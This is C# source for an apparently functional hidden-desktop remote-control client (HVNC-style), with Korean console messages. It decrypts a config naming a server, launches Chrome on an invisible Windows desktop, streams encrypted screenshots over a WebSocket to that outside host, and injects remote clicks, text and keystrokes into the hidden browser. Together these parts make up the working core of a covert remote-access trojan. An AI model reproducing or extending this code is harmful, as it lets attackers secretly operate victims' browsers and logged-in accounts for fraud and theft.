using System;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.WebSockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using RemoteShared;

namespace RemoteClient
{
    class Program
    {
        [DllImport("user32.dll")]
        static extern bool SetProcessDPIAware();

        [DllImport("user32.dll", SetLastError = true)]
        static extern IntPtr CreateDesktop(string lpszDesktop, IntPtr lpszDevice, IntPtr pDevmode, int dwFlags, uint dwDesiredAccess, IntPtr lpsa);

        [DllImport("user32.dll", SetLastError = true)]
        static extern bool SetThreadDesktop(IntPtr hDesktop);

        [DllImport("user32.dll")]
        static extern bool EnumDesktopWindows(IntPtr hDesktop, EnumWindowsProc lpfn, IntPtr lParam);

        [DllImport("user32.dll")]
        static extern bool EnumChildWindows(IntPtr hwndParent, EnumWindowsProc lpEnumFunc, IntPtr lParam);

        delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        static extern int GetClassName(IntPtr hWnd, StringBuilder lpClassName, int nMaxCount);

        [DllImport("user32.dll")]
        static extern bool IsWindowVisible(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern bool GetWindowRect(IntPtr hWnd, out RECT lpRect);

        [DllImport("user32.dll")]
        static extern bool PrintWindow(IntPtr hwnd, IntPtr hdcBlt, uint nFlags);

        [DllImport("user32.dll")]
        static extern bool PostMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        static extern bool CreateProcess(
            string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes,
            IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags,
            IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation);

        [StructLayout(LayoutKind.Sequential)]
        struct RECT { public int Left, Top, Right, Bottom; }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Auto)]
        struct STARTUPINFO
        {
            public int cb;
            public string lpReserved, lpDesktop, lpTitle;
            public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_INFORMATION { public IntPtr hProcess, hThread; public int dwProcessId, dwThreadId; }

        const uint GENERIC_ALL = 0x10000000;
        const uint PW_RENDERFULLCONTENT = 0x00000002;
        const uint WM_ACTIVATE = 0x0006;
        const uint WM_LBUTTONDOWN = 0x0201;
        const uint WM_LBUTTONUP = 0x0202;
        const uint WM_KEYDOWN = 0x0100;
        const uint WM_KEYUP = 0x0101;
        const uint WM_CHAR = 0x0102;

        static IntPtr _hDesktop = IntPtr.Zero;
        static IntPtr _mainHwnd = IntPtr.Zero;
        static IntPtr _inputHwnd = IntPtr.Zero;
        static ClientWebSocket _ws = new ClientWebSocket();
        static ClientConfig _config;

        static void Main(string[] args)
        {
            SetProcessDPIAware();

            string configPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "config.dat");
            if (!File.Exists(configPath))
            {
                Console.WriteLine("[오류] config.dat 파일이 없습니다. 서버에서 생성 후 같은 폴더에 배치하세요.");
                return;
            }

            _config = CryptoHelper.DecryptConfigFile(configPath);
            string serverUrl = $"ws://{_config.ServerIp}:{_config.ServerPort}/ws/agent";

            string desktopName = "Win48HiddenDesktop";
            _hDesktop = CreateDesktop(desktopName, IntPtr.Zero, IntPtr.Zero, 0, GENERIC_ALL, IntPtr.Zero);

            STARTUPINFO si = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)), lpDesktop = desktopName };
            string chromeCmd = @"C:\Program Files\Google\Chrome\Application\chrome.exe --disable-gpu --window-size=1280,800 --window-position=0,0 https://google.com";
            CreateProcess(null, chromeCmd, IntPtr.Zero, IntPtr.Zero, false, 0, IntPtr.Zero, null, ref si, out _);

            ConnectAndRunAsync(serverUrl).GetAwaiter().GetResult();
        }

        static async Task ConnectAndRunAsync(string serverUrl)
        {
            await _ws.ConnectAsync(new Uri(serverUrl), CancellationToken.None);
            Console.WriteLine("암호화 서버 연결 성공: " + serverUrl);

            Thread captureThread = new Thread(CaptureLoop) { IsBackground = true };
            captureThread.Start();

            byte[] buffer = new byte[16384];
            while (_ws.State == WebSocketState.Open)
            {
                var result = await _ws.ReceiveAsync(new ArraySegment<byte>(buffer), CancellationToken.None);
                if (result.MessageType == WebSocketMessageType.Close) break;

                byte[] cipherCmd = new byte[result.Count];
                Array.Copy(buffer, 0, cipherCmd, 0, result.Count);

                byte[] plainBytes = CryptoHelper.DecryptPacket(cipherCmd, _config.SessionKey);
                string cmd = Encoding.UTF8.GetString(plainBytes);
                ProcessCommand(cmd);
            }
        }

        static void CaptureLoop()
        {
            SetThreadDesktop(_hDesktop);
            Thread.Sleep(2000);

            while (_ws.State == WebSocketState.Open)
            {
                if (_mainHwnd == IntPtr.Zero)
                {
                    EnumDesktopWindows(_hDesktop, (hWnd, _) =>
                    {
                        if (!IsWindowVisible(hWnd)) return true;
                        StringBuilder sb = new StringBuilder(256);
                        GetClassName(hWnd, sb, sb.Capacity);
                        if (sb.ToString() == "Chrome_WidgetWin_1")
                        {
                            _mainHwnd = hWnd;
                            return false;
                        }
                        return true;
                    }, IntPtr.Zero);
                }

                if (_mainHwnd != IntPtr.Zero)
                {
                    if (_inputHwnd == IntPtr.Zero)
                    {
                        EnumChildWindows(_mainHwnd, (hWnd, _) =>
                        {
                            StringBuilder sb = new StringBuilder(256);
                            GetClassName(hWnd, sb, sb.Capacity);
                            if (sb.ToString() == "Chrome_RenderWidgetHostHWND")
                            {
                                _inputHwnd = hWnd;
                                return false;
                            }
                            return true;
                        }, IntPtr.Zero);
                    }

                    GetWindowRect(_mainHwnd, out RECT rect);
                    int w = rect.Right - rect.Left;
                    int h = rect.Bottom - rect.Top;

                    if (w > 0 && h > 0)
                    {
                        using (Bitmap bmp = new Bitmap(w, h))
                        {
                            using (Graphics g = Graphics.FromImage(bmp))
                            {
                                IntPtr hdc = g.GetHdc();
                                PrintWindow(_mainHwnd, hdc, PW_RENDERFULLCONTENT);
                                g.ReleaseHdc(hdc);
                            }

                            using (MemoryStream ms = new MemoryStream())
                            {
                                bmp.Save(ms, ImageFormat.Jpeg);
                                byte[] encryptedFrame = CryptoHelper.EncryptPacket(ms.ToArray(), _config.SessionKey);
                                _ws.SendAsync(new ArraySegment<byte>(encryptedFrame), WebSocketMessageType.Binary, true, CancellationToken.None).Wait();
                            }
                        }
                    }
                }
                Thread.Sleep(120);
            }
        }

        static void ProcessCommand(string cmd)
        {
            if (_mainHwnd == IntPtr.Zero) return;

            string[] parts = cmd.Split(new[] { '|' }, 3);

            if (parts[0] == "CLICK" && parts.Length == 3)
            {
                int rawX = int.Parse(parts[1]);
                int rawY = int.Parse(parts[2]);

                GetWindowRect(_mainHwnd, out RECT mainRect);
                IntPtr target = _mainHwnd;
                int adjX = rawX;
                int adjY = rawY;

                if (_inputHwnd != IntPtr.Zero && GetWindowRect(_inputHwnd, out RECT renderRect))
                {
                    int offsetX = renderRect.Left - mainRect.Left;
                    int offsetY = renderRect.Top - mainRect.Top;

                    if (rawX >= offsetX && rawY >= offsetY)
                    {
                        target = _inputHwnd;
                        adjX = rawX - offsetX;
                        adjY = rawY - offsetY;
                    }
                }

                IntPtr lParam = (IntPtr)((adjY << 16) | (adjX & 0xFFFF));
                PostMessage(target, WM_ACTIVATE, (IntPtr)1, IntPtr.Zero);
                PostMessage(target, WM_LBUTTONDOWN, (IntPtr)1, lParam);
                Thread.Sleep(20);
                PostMessage(target, WM_LBUTTONUP, IntPtr.Zero, lParam);
            }
            else if (parts[0] == "TEXT" && parts.Length >= 2)
            {
                IntPtr target = _inputHwnd != IntPtr.Zero ? _inputHwnd : _mainHwnd;
                PostMessage(target, WM_ACTIVATE, (IntPtr)1, IntPtr.Zero);
                foreach (char c in parts[1])
                    PostMessage(target, WM_CHAR, (IntPtr)c, IntPtr.Zero);
            }
            else if (parts[0] == "KEY" && parts.Length == 2)
            {
                IntPtr target = _inputHwnd != IntPtr.Zero ? _inputHwnd : _mainHwnd;
                int vk = int.Parse(parts[1]);
                PostMessage(target, WM_ACTIVATE, (IntPtr)1, IntPtr.Zero);
                PostMessage(target, WM_KEYDOWN, (IntPtr)vk, IntPtr.Zero);
                PostMessage(target, WM_KEYUP, (IntPtr)vk, IntPtr.Zero);
            }
        }
    }
}
